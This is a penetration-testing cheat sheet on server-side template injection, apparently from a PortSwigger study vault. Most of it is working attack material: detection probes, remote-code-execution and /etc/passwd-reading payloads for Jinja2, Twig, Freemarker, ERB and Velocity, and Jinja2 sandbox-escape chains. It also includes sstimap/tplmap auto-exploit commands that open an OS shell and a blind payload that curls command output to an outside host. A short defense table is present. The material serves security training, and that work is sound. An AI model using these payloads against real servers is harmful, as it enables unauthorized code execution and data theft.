# 🖨️ Server-Side Template Injection (SSTI)
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** User input is concatenated into a server-side template (Jinja2, Twig, Freemarker, Velocity, ERB…) instead of passed as data.
>
> **FLOW:** DETECT (`${{7*7}}`) → IDENTIFY ENGINE → EXPLORE OBJECTS → ESCAPE SANDBOX → RCE
>
> **PRIMARY CHECKS:** `{{7*7}}` · `${7*7}` · `<%= 7*7 %>` · `#{7*7}`
>
> **GOAL:** Read files, access environment/secrets, and reach remote code execution.

---

## 🎯 OBJECTIVE

Templates are meant to render *data* into a page. When your input becomes part of the *template source*, you can evaluate expressions — and most engines expose a path from expression evaluation to the underlying language's runtime, i.e. RCE. The method is: confirm evaluation → fingerprint the engine → walk its object graph to a function that runs OS commands.

---

# 🔎 01 — DETECTION & FINGERPRINT

> [!CHECK]
> Send a math probe in several syntaxes; `49` coming back means evaluation.

```text
{{7*7}}      → 49   (Jinja2, Twig)
${7*7}       → 49   (Freemarker, some)
${{7*7}}            (polyglot probe)
<%= 7*7 %>   → 49   (ERB / Ruby)
#{7*7}       → 49   (Ruby / Velocity-ish)
{{7*'7'}}    → 7777777 (Jinja2)  vs  49 (Twig)   ← disambiguates engine
```

```text
                 {{7*7}} evaluates?
                       │
            ┌──────────┴──────────┐
         7777777 (Jinja2)       49 (Twig/other)
```

---

# 💥 02 — EXPLOITATION BY ENGINE

## Jinja2 / Python
```python
# Quick identity / config dump
{{config}}
{{self.__init__.__globals__}}
# RCE (modern Jinja2)
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
# File read
{{ get_flashed_messages.__globals__.__builtins__.open('/etc/passwd').read() }}
```

## Twig / PHP
```twig
{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}
{{ ['id'] | filter('system') }}
```

## Freemarker / Java
```text
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
```

## ERB / Ruby
```erb
<%= system("id") %>
<%= `id` %>
```

## Velocity / Java
```text
#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")
```

> [!TIP]
> Let **tplmap** or **SSTImap** fingerprint and exploit automatically once you've confirmed injection: `python3 sstimap.py -u 'http://site/?name=*'`.

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> `{{7*7}}` returns `49`; an engine-specific RCE payload returns `id`/`whoami` output or reads `/etc/passwd`. Confirm the engine with the `{{7*'7'}}` differentiator before firing RCE payloads.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| Never build templates from user input | Pass user data as **context variables**, not template source |
| Logic-less / sandboxed engines | e.g. Mustache; or enable the engine's sandbox |
| Input validation | Reject template metacharacters where templates are unavoidable |

---

# ⚡ 05 — QUICK REFERENCE

| Engine | Detect | RCE |
|---|---|---|
| Jinja2 | `{{7*'7'}}`→`7777777` | `{{cycler.__init__.__globals__.os.popen('id').read()}}` |
| Twig | `{{7*7}}`→`49`, `{{7*'7'}}`→`49` | `{{['id']\|filter('system')}}` |
| Freemarker | `${7*7}` | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| ERB | `<%= 7*7 %>` | `<%= system("id") %>` |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **Confirm evaluation, then fingerprint, then escape to the runtime.** `{{7*7}}` vs `${7*7}` vs `<%= 7*7 %>` tells you the family; `{{7*'7'}}` splits Jinja2 from Twig. Every mainstream engine has a known object-graph path from expression → `os`/`Runtime` → command execution. SSTI is distinct from XSS: it runs on the *server*.

---

# 🧰 OPERATOR ARSENAL

### Jinja2 RCE variants (filter bypass)
```python
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ ''.__class__.__mro__[1].__subclasses__() }}       # find Popen index, then:
{{ ''.__class__.__mro__[1].__subclasses__()[LEN].__init__.__globals__['sys'].modules['os'].popen('id').read() }}
{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen('id').read()}}{% endif %}{% endfor %}
```
### Blind SSTI (OAST)
```python
{{ cycler.__init__.__globals__.os.popen('curl oast.site/`id`').read() }}
```
### Auto-exploit
```bash
python3 sstimap.py -u 'https://site/page?name=*' --os-shell
tplmap -u 'https://site/page?name=*'
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Confirmed evaluation (`{{7*7}}`/`${7*7}`/`<%= 7*7 %>`)
> - [ ] Disambiguated engine (`{{7*'7'}}` → Jinja2 vs Twig)
> - [ ] Reached runtime (os/Runtime) for RCE, or OAST for blind
> - [ ] Tried sandbox-escape chain if direct globals blocked
> - [ ] Captured `id`/hostname proof

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
